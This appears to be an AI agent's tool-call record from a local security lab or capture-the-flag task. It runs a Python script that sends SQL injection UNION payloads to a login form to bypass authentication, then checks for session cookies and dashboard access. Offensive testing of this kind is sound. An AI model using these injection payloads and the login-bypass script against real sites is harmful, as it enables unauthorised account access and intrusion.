# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport hashlib, urllib.request, urllib.parse, http.cookiejar\npw='password123'\nm=hashlib.md5(pw.encode()).hexdigest()\ncj=http.cookiejar.CookieJar()\nop=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))\ndef post(u,p):\n    data=urllib.parse.urlencode({'username':u,'password':p,'submit':'submit'}).encode()\n    return op.open(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10).read().decode()\nprint('union md5 11char:', post(\"xxx' UNION SELECT md5('password123')-- -\", pw))\nprint('union literal 11char:', post(\"xxx' UNION SELECT 'password123'-- -\", pw))\nfor c in cj: print('cookie',c.name,c.value)\ntry:\n    r=op.open('http://127.0.0.1:32827/dashboard.php',timeout=10)\n    d=r.read().decode()\n    print('dash',r.status,len(d),'Login' not in d[:200])\nexcept Exception as e: print('dash err',e)\nEOF","timeout":60},"identifier":"union_long_password"}
```

